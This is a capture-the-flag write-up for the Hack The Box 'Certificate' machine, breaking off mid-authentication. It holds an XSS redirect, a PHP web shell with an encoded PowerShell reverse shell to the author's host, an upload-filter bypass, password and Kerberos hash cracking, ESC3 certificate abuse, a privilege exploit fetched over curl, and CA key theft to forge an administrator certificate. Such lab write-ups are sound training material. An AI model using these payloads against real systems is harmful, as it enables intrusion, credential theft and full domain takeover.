# Certificate

> Imported from `/mnt/hgfs/CTF/HTB/Certificate.pdf`
> Category: `misc`

## Page 1

🎫
              Certificate
                Box name: Certificate
                Link: https://app.hackthebox.com/machines/Certificate
                Ip: 10.10.11.71
                Level: Hard
                Os: Windows



              Enumeration
              To start with enumeration we launch nmapautomator to get all open ports and services

                nmapautomator --host 10.10.11.71 --type all


              Open ports and services

                PORT STATE SERVICE              VERSION
                53/tcp open domain            Simple DNS Plus
                80/tcp open http            Apache httpd 2.4.58 (OpenSSL/3.1.3 PHP/8.0.30)
                |_http-title: Did not follow redirect to http://certificate.htb/
                |_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.0.30
                88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-06-17 16:45:01Z)
                135/tcp open msrpc            Microsoft Windows RPC
                139/tcp open netbios-ssn Microsoft Windows netbios-ssn
                389/tcp open ldap            Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Sit
                e: Default-First-Site-Name)
                |_ssl-date: 2025-06-17T16:46:29+00:00; +8h00m01s from scanner time.
                | ssl-cert: Subject: commonName=DC01.certificate.htb
                | Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.certificate.ht
                b
                | Not valid before: 2024-11-04T03:14:54
                |_Not valid after: 2025-11-04T03:14:54
                445/tcp open microsoft-ds?
                464/tcp open kpasswd5?
                593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
                636/tcp open ssl/ldap         Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Sit
                e: Default-First-Site-Name)




Certificate                                                                                                             1

## Page 2

|_ssl-date: 2025-06-17T16:46:30+00:00; +8h00m01s from scanner time.
                | ssl-cert: Subject: commonName=DC01.certificate.htb
                | Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.certificate.ht
                b
                | Not valid before: 2024-11-04T03:14:54
                |_Not valid after: 2025-11-04T03:14:54
                3268/tcp open ldap         Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Sit
                e: Default-First-Site-Name)
                | ssl-cert: Subject: commonName=DC01.certificate.htb
                | Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.certificate.ht
                b
                | Not valid before: 2024-11-04T03:14:54
                |_Not valid after: 2025-11-04T03:14:54
                |_ssl-date: 2025-06-17T16:46:29+00:00; +8h00m01s from scanner time.
                3269/tcp open ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Si
                te: Default-First-Site-Name)
                |_ssl-date: 2025-06-17T16:46:30+00:00; +8h00m01s from scanner time.
                | ssl-cert: Subject: commonName=DC01.certificate.htb
                | Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.certificate.ht
                b
                | Not valid before: 2024-11-04T03:14:54
                |_Not valid after: 2025-11-04T03:14:54
                5985/tcp open http        Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
                |_http-title: Not Found
                |_http-server-header: Microsoft-HTTPAPI/2.0
                Service Info: Hosts: certificate.htb, DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

              We have a web server and common windows services

              Web server enumeration




              On the website we have capacity to login and create an account




Certificate                                                                                                          2

## Page 3

When i create an account as a student wit the username <script>alert("1")</script> and try to login we get
              this




              Now let me try getting the admin cookies or something like that

                <script>window.location="http://10.10.14.197/reverse.php"</script>

              But nothing let me see which technologies are running here

                whatweb http://certificate.htb
                http://certificate.htb [200 OK] Apache[2.4.58], Bootstrap, Cookies[PHPSESSID], Country[RESERVE
                D][ZZ], HTML5, HTTPServer[Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.0.30], HttpOnly[PHPSE
                SSID], IP[10.10.11.71], JQuery[2.2.4], Meta-Author[colorlib], OpenSSL[3.1.3], PHP[8.0.30], Script[tex
                t/javascript], Title[Certificate | Your portal for certification], X-Powered-By[PHP/8.0.30]

              Here we see that we have PHP so let us launch a scan with PHP extension

                gobuster dir -u http://certificate.htb/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.t
                xt -t 100 -x php


              The result




Certificate                                                                                                                3

## Page 4

===============================================================
                Starting gobuster in directory enumeration mode
                ===============================================================
                /.htaccess         (Status: 403) [Size: 304]
                /.htpasswd          (Status: 403) [Size: 304]
                /.htpasswd.php        (Status: 403) [Size: 304]
                /.htaccess.php       (Status: 403) [Size: 304]
                /About.php          (Status: 200) [Size: 14826]
                /Blog.php          (Status: 200) [Size: 21940]
                /DB.php            (Status: 200) [Size: 0]
                /Index.php         (Status: 200) [Size: 22420]
                /Login.php          (Status: 200) [Size: 9412]
                /about.php          (Status: 200) [Size: 14826]
                /contacts.php        (Status: 200) [Size: 10605]
                /courses.php         (Status: 302) [Size: 0] [--> login.php]
                /db.php           (Status: 200) [Size: 0]
                /examples          (Status: 503) [Size: 404]
                /footer.php        (Status: 200) [Size: 2955]
                /header.php         (Status: 200) [Size: 1848]
                /index.php         (Status: 200) [Size: 22420]
                /licenses         (Status: 403) [Size: 423]
                /login.php         (Status: 200) [Size: 9412]
                /logout.php         (Status: 302) [Size: 0] [--> login.php]
                /register.php       (Status: 200) [Size: 10916]
                /static          (Status: 301) [Size: 343] [--> http://certificate.htb/static/]
                /upload.php         (Status: 302) [Size: 0] [--> login.php]


              Here we have upload.php page let us accessing to this page




              when i give the error message to chatgpt see it’s answer

                Good thinking — yes, it absolutely could be a different parameter name like:
                  si_d
                  s_id
                  session_id




Certificate                                                                                       4

## Page 5

So let me try brute forcing it with gobuster

                gobuster fuzz -u "http://certificate.htb/upload.php?s_id=FUZZ" -w 1-100.txt -t 100 -H "Cookie: PH
                PSESSID=ue6384fivhcr4ddv35gism94mf" | grep "Status=200"




              Let us access to theses pages




              I decide to create a pdf file, zip it and upload it


                echo "this is petstar" > petstar.pdf
                zip petstar.zip petstar.pdf


              When i upload it i’m able to access to the file via this link

                http://certificate.htb/static/uploads/3d5dfb6bb35fa5aac68ce740f272b777/petstar.pdf


              When i try to upload directly a zip of reverse shell it did not work so let me obfuscate it.


                ###The reverse shell file
                cat my_files/shell.php
                <?php
                  shell_exec("powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB




Certificate                                                                                                         5

## Page 6

0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwA
                aQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQA5ADcAIgAsADEAMgAzADQAKQA7A
                CQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtA
                CgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAz
                ADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAu
                AFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgB
                nAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQB
                PAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeA
                B0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAK
                AAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAK
                ABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4A
                ZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrAC
                AAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACI
                AOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG
                4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiA
                GEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5
                AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAd
                AByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMA
                ZQAoACkA");
                ?>



                ###Obfuscation Consider that we already have petstar.zip file and theshell.php is into my_files fold
                er
                zip -r my_files.zip my_files
                cat petstar.zip my_files.zip > pepe.zip



                ##"Now we upload the pepe.zip file and access to it at:
                http://certificate.htb/static/uploads/3d5dfb6bb35fa5aac68ce740f272b777/my_files/shell.php/




              Now we have access to the system as Xampuser so let us search for some other information's. Now we
              can read the database content


                PS C:\xampp\htdocs\certificate.htb> type db.php
                <?php
                // Database connection using PDO
                try {
                   $dsn = 'mysql:host=localhost;dbname=Certificate_WEBAPP_DB;charset=utf8mb4';
                     $db_user = 'certificate_webapp_user'; // Change to your DB username
                     $db_passwd = 'cert!f!c@teDBPWD'; // Change to your DB password
                     $options = [
                       PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,



Certificate                                                                                                            6

## Page 7

PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
                     ];
                      $pdo = new PDO($dsn, $db_user, $db_passwd, $options);
                   } catch (PDOException $e) {
                     die('Database connection failed: ' . $e->getMessage());
                   }
                   ?>
                   PS C:\xampp\htdocs\certificate.htb>

              After that let us access to users data


                   PS C:\> C:\xampp\mysql\bin\mysql.exe -u 'certificate_webapp_user' -p'cert!f!c@teDBPWD' -e 'use
                   certificate_webapp_db; select * from users;'
                   id first_name last_name username email password created_at role is_active
                   1 Lorra Armessa Lorra.AAA lorra.aaa@certificate.htb $2y$04$bZs2FUjVRiFswY84CUR8ve02y
                   muiy0QD23XOKFuT6IM2sBbgQvEFG 2024-12-23 12:43:10 teacher 1
                   6 Sara Laracrof Sara1200 sara1200@gmail.com $2y$04$pgTOAkSnYMQoILmL6MRXLOOfFl
                   ZUPR4lAD2kvWZj.i/dyvXNSqCkK 2024-12-23 12:47:11 teacher 1
                   7 John Wood Johney johny009@mail.com $2y$04$VaUEcSd6p5NnpgwnHyh8zey13zo/hL7jf
                   Qd9U.PGyEW3yqBf.IxRq 2024-12-23 13:18:18 student 1
                   8 Havok Watterson havokww havokww@hotmail.com $2y$04$XSXoFSfcMoS5Zp8ojTeUSOj
                   6ENEun6oWM93mvRQgvaBufba5I5nti 2024-12-24 09:08:04 teacher 1
                   9 Steven Roman stev steven@yahoo.com $2y$04$6FHP.7xTHRGYRI9kRIo7deUHz0LX.vx2ix
                   wv0cOW6TDtRGgOhRFX2 2024-12-24 12:05:05 student 1
                   10 Sara Brawn sara.b sara.b@certificate.htb $2y$04$CgDe/Thzw/Em/M4SkmXNbu0YdFo6u
                   Us3nB.pzQPV.g8UdXikZNdH6 2024-12-25 21:31:26 admin 1

              Recap

               ID                 Name            Username          Email                       Role      Is Active

               1                  Lorra Armessa   Lorra.AAA         lorra.aaa@certificate.htb   Teacher   ✅
               6                  Sara Laracrof   Sara1200          sara1200@gmail.com          Teacher   ✅
               7                  John Wood       Johney            johny009@mail.com           Student   ✅
               8
                                  Havok
                                  Watterson
                                                  havokww           havokww@hotmail.com         Teacher   ✅
               9                  Steven Roman    stev              steven@yahoo.com            Student   ✅
               10                 Sara Brawn      sara.b            sara.b@certificate.htb      Admin     ✅
              Now go to see which users we have on the system

                     Directory: C:\users



                   Mode           LastWriteTime          Length Name
                   ----          -------------  ------ ----
                   d-----     12/30/2024 8:33 PM           Administrator
                   d-----     11/23/2024 6:59 PM               akeder.kh
                   d-----      11/4/2024 12:55 AM              Lion.SK
                   d-r---     11/3/2024 1:05 AM               Public




Certificate                                                                                                           7

## Page 8

d-----      11/3/2024 7:26 PM              Ryan.K
                d-----     11/26/2024 4:12 PM              Sara.B
                d-----     12/29/2024 5:30 PM               xamppuser

              We see that only sara which is admin is there so let us try cracking her password


                cat hash.txt
                $2y$04$CgDe/Thzw/Em/M4SkmXNbu0YdFo6uUs3nB.pzQPV.g8UdXikZNdH6

                ┌──(thierry    ㉿thierry)-[~/Desktop/rooms/Hackthebox/certificate]
                └─$ hashcat -m 3200 -a 0 hash.txt /usr/share/wordlists/seclists/Passwords/xato-net-10-million-p
                asswords-1000000.txt
                hashcat (v6.2.6) starting


                <SNIP>


                $2y$04$CgDe/Thzw/Em/M4SkmXNbu0YdFo6uUs3nB.pzQPV.g8UdXikZNdH6:Blink182


                Session..........: hashcat
                Status...........: Cracked
                Hash.Mode........: 3200 (bcrypt $2*$, Blowfish (Unix))
                Hash.Target......: $2y$04$CgDe/Thzw/Em/M4SkmXNbu0YdFo6uUs3nB.pzQPV.g8U...kZNdH6
                Time.Started.....: Thu Jun 19 05:12:43 2025 (12 secs)
                Time.Estimated...: Thu Jun 19 05:12:55 2025 (0 secs)
                Kernel.Feature...: Pure Kernel
                Guess.Base.......: File (/usr/share/wordlists/seclists/Passwords/xato-net-10-million-passwords-100
                0000.txt)
                Guess.Queue......: 1/1 (100.00%)
                Speed.#1.........: 1945 H/s (6.93ms) @ Accel:4 Loops:16 Thr:1 Vec:1
                Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
                Progress.........: 22880/1000000 (2.29%)
                Rejected.........: 0/22880 (0.00%)
                Restore.Point....: 22864/1000000 (2.29%)
                Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-16
                Candidate.Engine.: Device Generator
                Candidates.#1....: PORSCHE -> Angel
                Hardware.Mon.#1..: Temp: 74c Util: 90%

                Started: Thu Jun 19 05:11:35 2025
                Stopped: Thu Jun 19 05:12:56 2025

              Now we have the password of the user Sara.B let us connect via winrm


                evil-winrm -i 10.10.11.71 -u Sara.B -p 'Blink182'


                Evil-WinRM shell v3.7


                Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_d
                etection_proc' for module Reline




Certificate                                                                                                          8

## Page 9

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#
                Remote-path-completion


                Info: Establishing connection to remote endpoint
                *Evil-WinRM* PS C:\Users\Sara.B\Documents>


              We check to see if we have the flag. As we did not have it let us continue the enumeration with
              bloodhound


                bloodhound-python -dc DC01.certificate.htb -u 'Sara.B' -p 'Blink182' -d certificate.htb -c All -o blo
                odhound_results.json -ns 10.10.11.71
                INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
                INFO: Found AD domain: certificate.htb
                INFO: Getting TGT for user
                WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos Sessio
                nError: KRB_AP_ERR_SKEW(Clock skew too great)
                INFO: Connecting to LDAP server: DC01.certificate.htb
                INFO: Found 1 domains
                INFO: Found 1 domains in the forest
                INFO: Found 3 computers
                INFO: Connecting to LDAP server: DC01.certificate.htb
                INFO: Found 19 users
                INFO: Found 58 groups
                INFO: Found 2 gpos
                INFO: Found 1 ous
                INFO: Found 19 containers
                INFO: Found 0 trusts
                INFO: Starting computer enumeration with 10 workers
                INFO: Querying computer: WS-05.certificate.htb
                INFO: Querying computer: WS-01.certificate.htb


              We found nothing but we found a pcap file




Certificate                                                                                                             9

## Page 10

After i extract these result and open the file with networkminer




              Here we see that we have Lion.Sk kerberos password so let us use john and hashcat to decode it


                             ㉿
                ┌──(thierry thierry)-[~/Desktop/rooms/Hackthebox/certificate]
                └─$ krb2john
                Usage: /usr/bin/krb2john <.pdml files>


                tshark -r sample.pcap -T pdml > sample.pdml; /usr/bin/krb2john sample.pdml


                             ㉿
                ┌──(thierry thierry)-[~/Desktop/rooms/Hackthebox/certificate]
                └─$ tshark -r WS-01_PktMon.pcap -T pdml > sample.pdml; krb2john sample.pdml
                [-] Hash might be broken, etype != 23 and salt not found!
                Lion.SK:$krb5pa$18$Lion.SK$CERTIFICATE$$23f5159fa1c66ed7b0e561543eba6c010cd31f7e4a4
                377c2925cf306b98ed1e4f3951a50bc083c9bc0f16f0f586181c9d4ceda3fb5e852f0
                Currently unsupported etype 18 found!
                Currently unsupported etype 18 found!
                Unable to find kerberos.salt value. Please report this bug to us!

              Now we try to crack it


                hashcat -m 19900 -a 0 hash3.txt /usr/share/wordlists/rockyou.txt


                <...>


                Dictionary cache hit:
                * Filename..: /usr/share/wordlists/rockyou.txt
                * Passwords.: 14344385
                * Bytes.....: 139921507
                * Keyspace..: 14344385


                $krb5pa$18$Lion.SK$CERTIFICATE.HTB$23f5159fa1c66ed7b0e561543eba6c010cd31f7e4a4377c
                2925cf306b98ed1e4f3951a50bc083c9bc0f16f0f586181c9d4ceda3fb5e852f0:!QAZ2wsx


                Session..........: hashcat
                Status...........: Cracked
                Hash.Mode........: 19900 (Kerberos 5, etype 18, Pre-Auth)
                Hash.Target......: $krb5pa$18$Lion.SK$CERTIFICATE.HTB$23f5159fa1c66ed7...e852f0
                Time.Started.....: Sat Jun 21 05:06:06 2025 (4 secs)
                Time.Estimated...: Sat Jun 21 05:06:10 2025 (0 secs)
                Kernel.Feature...: Pure Kernel
                Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
                Guess.Queue......: 1/1 (100.00%)




Certificate                                                                                                    10

## Page 11

Speed.#1.........:   3900 H/s (8.87ms) @ Accel:32 Loops:1024 Thr:1 Vec:8
                Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
                Progress.........: 13952/14344385 (0.10%)
                Rejected.........: 0/13952 (0.00%)
                Restore.Point....: 13824/14344385 (0.10%)
                Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:3072-4095
                Candidate.Engine.: Device Generator
                Candidates.#1....: goodman -> garage
                Hardware.Mon.#1..: Temp: 75c Util: 94%


                Started: Sat Jun 21 05:06:05 2025


              Now we have the password of Lion


                Lion.SK : !QAZ2wsx


              let us login with theses credentials

                evil-winrm -i 10.10.11.71 -u Lion.SK -p '!QAZ2wsx'




              Privilege escalation
              In first case we search in bloodhound to see which permissions we have




Certificate                                                                                     11

## Page 12

here we are member of 3 groups and the interesting one is DOMAIN CRA MANAGERS


                Group: DOMAIN CRA MANAGERS
                Description: The members of this security group are responsible for issuing and revoking multiple
                certificates for the domain users

              So let us search for vulnerable certificates


                certipy-ad find -u 'Lion.SK' -p '!QAZ2wsx' -dc-ip 10.10.11.71 -vulnerable -stdout
                Certipy v5.0.2 - by Oliver Lyak (ly4k)

                [*] Finding certificate templates
                [*] Found 35 certificate templates
                [*] Finding certificate authorities
                [*] Found 1 certificate authority
                [*] Found 12 enabled certificate templates
                [*] Finding issuance policies
                [*] Found 18 issuance policies
                [*] Found 0 OIDs linked to templates
                [*] Retrieving CA configuration for 'Certificate-LTD-CA' via RRP
                [!] Failed to connect to remote registry. Service should be starting now. Trying again...
                [*] Successfully retrieved CA configuration for 'Certificate-LTD-CA'
                [*] Checking web enrollment for CA 'Certificate-LTD-CA' @ 'DC01.certificate.htb'
                [!] Error checking web enrollment: timed out
                [!] Use -debug to print a stacktrace
                [*] Enumeration output:
                Certificate Authorities
                 0
                  CA Name                      : Certificate-LTD-CA
                  DNS Name                     : DC01.certificate.htb
                  Certificate Subject           : CN=Certificate-LTD-CA, DC=certificate, DC=htb
                  Certificate Serial Number        : 75B2F4BBF31F108945147B466131BDCA
                  Certificate Validity Start        : 2024-11-03 22:55:09+00:00
                  Certificate Validity End          : 2034-11-03 23:05:09+00:00




Certificate                                                                                                         12

## Page 13

Web Enrollment
                 HTTP
                  Enabled                   : False
                 HTTPS
                  Enabled                   : False
                User Specified SAN               : Disabled
                Request Disposition         : Issue
                Enforce Encryption for Requests : Enabled
                Active Policy                : CertificateAuthority_MicrosoftDefault.Policy
                Permissions
                 Owner                      : CERTIFICATE.HTB\Administrators
                 Access Rights
                  ManageCa                    : CERTIFICATE.HTB\Administrators
                                          CERTIFICATE.HTB\Domain Admins
                                          CERTIFICATE.HTB\Enterprise Admins
                  ManageCertificates             : CERTIFICATE.HTB\Administrators
                                          CERTIFICATE.HTB\Domain Admins
                                          CERTIFICATE.HTB\Enterprise Admins
                  Enroll                  : CERTIFICATE.HTB\Authenticated Users
              Certificate Templates
               0
                Template Name                   : Delegated-CRA
                Display Name                   : Delegated-CRA
                Certificate Authorities          : Certificate-LTD-CA
                Enabled                     : True
                Client Authentication            : False
                Enrollment Agent                : True
                Any Purpose                   : False
                Enrollee Supplies Subject             : False
                Certificate Name Flag            : SubjectAltRequireUpn
                                          SubjectAltRequireEmail
                                          SubjectRequireEmail
                                          SubjectRequireDirectoryPath
                Enrollment Flag                : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
                Private Key Flag               : ExportableKey
                Extended Key Usage                   : Certificate Request Agent
                Requires Manager Approval             : False
                Requires Key Archival             : False
                Authorized Signatures Required           :0
                Schema Version                  :2
                Validity Period               : 1 year
                Renewal Period                   : 6 weeks
                Minimum RSA Key Length                  : 2048
                Template Created                : 2024-11-05T19:52:09+00:00
                Template Last Modified             : 2024-11-05T19:52:10+00:00
                Permissions
                 Enrollment Permissions
                  Enrollment Rights            : CERTIFICATE.HTB\Domain CRA Managers




Certificate                                                                                   13

## Page 14

CERTIFICATE.HTB\Domain Admins
                                               CERTIFICATE.HTB\Enterprise Admins
                    Object Control Permissions
                      Owner                   : CERTIFICATE.HTB\Administrator
                      Full Control Principals     : CERTIFICATE.HTB\Domain Admins
                                               CERTIFICATE.HTB\Enterprise Admins
                      Write Owner Principals    : CERTIFICATE.HTB\Domain Admins
                                         CERTIFICATE.HTB\Enterprise Admins
                      Write Dacl Principals             : CERTIFICATE.HTB\Domain Admins
                                          CERTIFICATE.HTB\Enterprise Admins
                      Write Property Enroll     : CERTIFICATE.HTB\Domain Admins
                                               CERTIFICATE.HTB\Enterprise Admins
                   [+] User Enrollable Principals           : CERTIFICATE.HTB\Domain CRA Managers
                   [!] Vulnerabilities
                    ESC3                          : Template has Certificate Request Agent EKU set.


              Now we have our vulnerable template which is Delegated-CRA vulnerable to ESC3
              I found an article for that


                ADCS ESC3: Enrollment Agent Template
                Explore the ADCS ESC3 Enrollment Agent Template flaw to understand privilege
                escalation via misconfigured certificate templates.


                   https://www.hackingarticles.in/adcs-esc3-enrollment-agent-template/



              Requesting Ryan.K certificate
              Use the vulnerable template to request a certificate for your own user


                certipy-ad req -u 'Lion.SK' -p '!QAZ2wsx' -dc-ip 10.10.11.71 -ca Certificate-LTD-CA -target 'DC01.c
                ertificate.htb' -template 'Delegated-CRA'




              If successful, certipy-ad generates and saves a .pfx certificate file of one target user . As we have only 2
              users we try for them

                certipy-ad req -u 'lion.sk@CERTIFICATE.HTB' -p "\!QAZ2wsx" -dc-ip '10.10.11.71' -target 'DC01.CER
                TIFICATE.HTB' -ca 'Certificate-LTD-CA' -template 'SignedUser' -pfx 'lion.sk.pfx' -on-behalf-of 'CE
                RTIFICATE\ryan.k'




Certificate                                                                                                                  14

## Page 15

Now trying to have the hash of the user Ryan


                certipy-ad auth -pfx ryan.k.pfx -dc-ip 10.10.11.71
                Certipy v5.0.2 - by Oliver Lyak (ly4k)


                [*] Certificate identities:
                [*] SAN UPN: 'ryan.k@certificate.htb'
                [*]   Security Extension SID: 'S-1-5-21-515537669-4223687196-3249690583-1117'
                [*] Using principal: 'ryan.k@certificate.htb'
                [*] Trying to get TGT...
                [*] Got TGT
                [*] Saving credential cache to 'ryan.k.ccache'
                [*] Wrote credential cache to 'ryan.k.ccache'
                [*] Trying to retrieve NT hash for 'ryan.k'
                [*] Got hash for 'ryan.k@certificate.htb': aad3b435b51404eeaad3b435b51404ee:b1bc3d70e70f4f
                36b1509a65ae1a2ae6


              Accessing to Ryan Account
              Now we have his hash let us connect as him to see if it works

                evil-winrm -i 10.10.11.71 -u Ryan.K -H b1bc3d70e70f4f36b1509a65ae1a2ae6




              So let us see in bloodhound his privileges




Certificate                                                                                                  15

## Page 16

First we see that our user is member of Domain Storage Managers

              Manual enumeration
              Nothing found after these information so let us begin manual enumeration

                *Evil-WinRM* PS C:\Users\Ryan.K> whoami /priv

                PRIVILEGES INFORMATION
                ----------------------

                Privilege Name             Description               State
                ============================= ================================ =======
                SeMachineAccountPrivilege         Add workstations to domain    Enabled
                SeChangeNotifyPrivilege         Bypass traverse checking   Enabled
                SeManageVolumePrivilege          Perform volume maintenance tasks Enabled
                SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
                *Evil-WinRM* PS C:\Users\Ryan.K>

              Let me focus on SeManageVolumePrivilege




Certificate                                                                                 16

## Page 17

Active Directory Pentesting | Offensive Security Proving Grounds Access Writeup
                Introduction
                    https://motasemhamdan.medium.com/active-directory-pentesting-offensive-security-pr
                oving-grounds-access-writeup-ddf4f3c6fcb9




                Exploit: https://github.com/CsEnox/SeManageVolumeExploit/releases/tag/public

                Vuln Decription: The SeManageVolumePrivilege privilege in Windows allows a user to perform volu
                me-related operations, such as defragmenting, mounting, or dismounting a volume. This privilege i
                s normally restricted to highly privileged accounts, like Administrators.

              Now let me upload the exploit file on the box

                *Evil-WinRM* PS C:\Users\Ryan.K> curl http://10.10.14.197/SeManageVolumeExploit.exe -o SeMana
                geVolumeExploit.exe
                *Evil-WinRM* PS C:\Users\Ryan.K> dir



                   Directory: C:\Users\Ryan.K



                Mode               LastWriteTime           Length Name
                ----              -------------   ------ ----
                d-r---         9/15/2018 12:12 AM          Desktop
                d-r---         11/3/2024 7:26 PM                  Documents
                d-r---         9/15/2018 12:12 AM                 Downloads
                d-r---         9/15/2018 12:12 AM                 Favorites
                d-r---         9/15/2018 12:12 AM                 Links
                d-r---         9/15/2018 12:12 AM                 Music
                d-r---         9/15/2018 12:12 AM                 Pictures
                d-----         9/15/2018 12:12 AM                 Saved Games
                d-r---         9/15/2018 12:12 AM                 Videos
                -a----         6/22/2025 9:43 AM               12288 SeManageVolumeExploit.exe



                *Evil-WinRM* PS C:\Users\Ryan.K>

              Now let me execute it and see my new privileges




Certificate                                                                                                         17

## Page 18

After running the exploit, some privileges have been changed and now we could write to C:\Windows
              let me try

                *Evil-WinRM* PS C:\Users\Ryan.K> echo "certificate box" > C:\Windows\htb.txt
                *Evil-WinRM* PS C:\Users\Ryan.K> type C:\Windows\htb.txt
                certificate box
                *Evil-WinRM* PS C:\Users\Ryan.K>


              Exporting the certificate private key
              Since we have write access to C:\Windows\ , we can use it as a drop location to export the certificate.
              The next step is to run:

                certutil -exportPFX my "Certificate-LTD-CA" C:\Windows\ca.pfx


              This will export the certificate and its private key (issued in the ESC3 attack) into the C:\Windows\ folder,
              which we can access later to download the .pfx file. This is especially useful in a CTF when standard
              paths like C:\Temp\ or user folders are locked down. Once we have the .pfx , we can import it with tools
              like Certipy or Rubeus and authenticate as the target user (e.g., Ryan.K or a domain admin).

                *Evil-WinRM* PS C:\> mkdir temp



                  Directory: C:\



                Mode            LastWriteTime        Length Name
                ----          -------------       ------ ----
                d-----      6/22/2025 10:05 AM               temp



                *Evil-WinRM* PS C:\> cd temp
                *Evil-WinRM* PS C:\temp> certutil -exportPFX my "Certificate-LTD-CA" C:\temp\ca.pfx
                my "Personal"
                ================ Certificate 2 ================




Certificate                                                                                                                   18

## Page 19

Serial Number: 75b2f4bbf31f108945147b466131bdca
                Issuer: CN=Certificate-LTD-CA, DC=certificate, DC=htb
                 NotBefore: 11/3/2024 3:55 PM
                NotAfter: 11/3/2034 4:05 PM
                Subject: CN=Certificate-LTD-CA, DC=certificate, DC=htb
                Certificate Template Name (Certificate Type): CA
                CA Version: V0.0
                Signature matches Public Key
                Root Certificate: Subject matches Issuer
                Template: CA, Root Certification Authority
                Cert Hash(sha1): 2f02901dcff083ed3dbb6cb0a15bbfee6002b1a8
                 Key Container = Certificate-LTD-CA
                 Unique container name: 26b68cbdfcd6f5e467996e3f3810f3ca_7989b711-2e3f-4107-9aae-fb8df
                2e3b958
                 Provider = Microsoft Software Key Storage Provider
                Signature test passed
                Enter new password for output file C:\temp\ca.pfx:
                Enter new password:
                Confirm new password:
                CertUtil: -exportPFX command completed successfully.
                *Evil-WinRM* PS C:\temp> dir



                  Directory: C:\temp



                Mode            LastWriteTime      Length Name
                ----         -------------   ------ ----
                -a----     6/22/2025 10:05 AM        2675 ca.pfx



                *Evil-WinRM* PS C:\temp> download ca.pfx


                Info: Downloading C:\temp\ca.pfx to ca.pfx

                Info: Download successful!
                *Evil-WinRM* PS C:\temp>


              Geting administrator hash
              Now we have that let us forge it to impersonate the admin certificate and get his hash


                certipy-ad forge -ca-pfx ca.pfx -upn 'administrator@certificate.htb' -out forged_admin.pfx
                Certipy v5.0.2 - by Oliver Lyak (ly4k)


                [*] Saving forged certificate and private key to 'forged_admin.pfx'
                [*] Wrote forged certificate and private key to 'forged_admin.pfx'


                            ㉿
                ┌──(thierry thierry)-[~/Desktop/rooms/Hackthebox/certificate]
                └─$ certipy-ad auth -dc-ip '10.10.11.71' -pfx 'forged_admin.pfx' -username 'administrator' -domain




Certificate                                                                                                          19

## Page 20

'certificate.htb'
                Certipy v5.0.2 - by Oliver Lyak (ly4k)

                [*] Certificate identities:
                [*] SAN UPN: 'administrator@certificate.htb'
                [*] Using principal: 'administrator@certificate.htb'
                [*] Trying to get TGT...
                [*] Got TGT
                [*] Saving credential cache to 'administrator.ccache'
